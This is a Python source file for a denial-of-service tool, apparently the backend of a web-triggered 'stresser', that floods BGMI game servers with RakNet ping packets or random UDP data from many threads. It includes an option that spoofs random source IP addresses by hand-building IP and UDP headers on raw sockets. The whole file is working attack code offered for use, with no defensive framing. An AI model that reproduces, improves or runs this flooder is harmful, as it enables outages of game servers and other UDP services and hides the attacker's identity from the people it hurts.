import socket
import struct
import random
import time
import threading

# ---------------- BGMI (RakNet) Payload ----------------
def raknet_ping():
    """RakNet UNCONNECTED_PING (0x01) – used by BGMI/Bedrock"""
    magic = b'\x00\xff\xff\x00\xfe\xfe\xfe\xfe\xfd\xfd\xfd\xfd\x12\x34\x56\x78'
    timestamp = struct.pack('<Q', int(time.time() * 1000))
    return b'\x01' + timestamp + magic

def generic_udp_garbage(size=1400):
    """Fallback – random payload for maximum throughput"""
    return random._urandom(size)

# ---------------- Attack Engine ----------------
def bgmi_udp_flood(target_ip, target_port, duration, threads=10, spoof=False):
    """
    High‑performance UDP flood for BGMI.
    - Sends RakNet ping packets by default.
    - spoof=True randomises source IP (requires root / CAP_NET_RAW).
    """
    payload_gen = raknet_ping  # BGMI expects RakNet
    # For even more throughput, you can alternate with garbage:
    # payload_gen = lambda: random.choice([raknet_ping, generic_udp_garbage])()

    def _flood():
        end_time = time.time() + duration

        # Choose socket type
        if spoof:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_UDP)
                sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
            except PermissionError:
                print("Spoofing requires root. Falling back to normal UDP.")
                sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                spoof_local = False
            else:
                spoof_local = True
        else:
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            spoof_local = False

        # Fast send function – non‑spoof is faster
        if not spoof_local:
            def send_packet():
                sock.sendto(payload_gen(), (target_ip, target_port))
        else:
            # Raw socket with IP_HDRINCL – craft full packet each time
            def send_packet():
                src_ip = socket.inet_aton(f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}")
                dst_ip = socket.inet_aton(target_ip)
                payload = payload_gen()
                # IP header (20B) + UDP header (8B)
                ip_header = struct.pack('!BBHHHBBH4s4s',
                    0x45, 0, 20 + 8 + len(payload),  # total length
                    random.randint(0,65535), 0, 255, socket.IPPROTO_UDP, 0,
                    src_ip, dst_ip)
                udp_header = struct.pack('!HHHH',
                    random.randint(1024,65535), target_port,
                    8 + len(payload), 0)
                sock.sendto(ip_header + udp_header + payload, (target_ip, 0))

        # Flood loop – send as fast as possible
        while time.time() < end_time:
            # Batch sends for efficiency
            for _ in range(100):
                send_packet()
            # Tiny sleep to avoid hogging CPU – adjust as needed
            # time.sleep(0.0001)

        sock.close()

    # Launch threads
    for _ in range(threads):
        t = threading.Thread(target=_flood)
        t.daemon = True
        t.start()

# Wrapper used by Flask API
def launch_attack(target_ip, target_port, duration, method, concurrent=1):
    print(f"[BGMI] Attacking {target_ip}:{target_port} for {duration}s with {concurrent} threads")
    # 'method' is ignored – always RakNet UDP
    bgmi_udp_flood(target_ip, target_port, duration, concurrent, spoof=False)
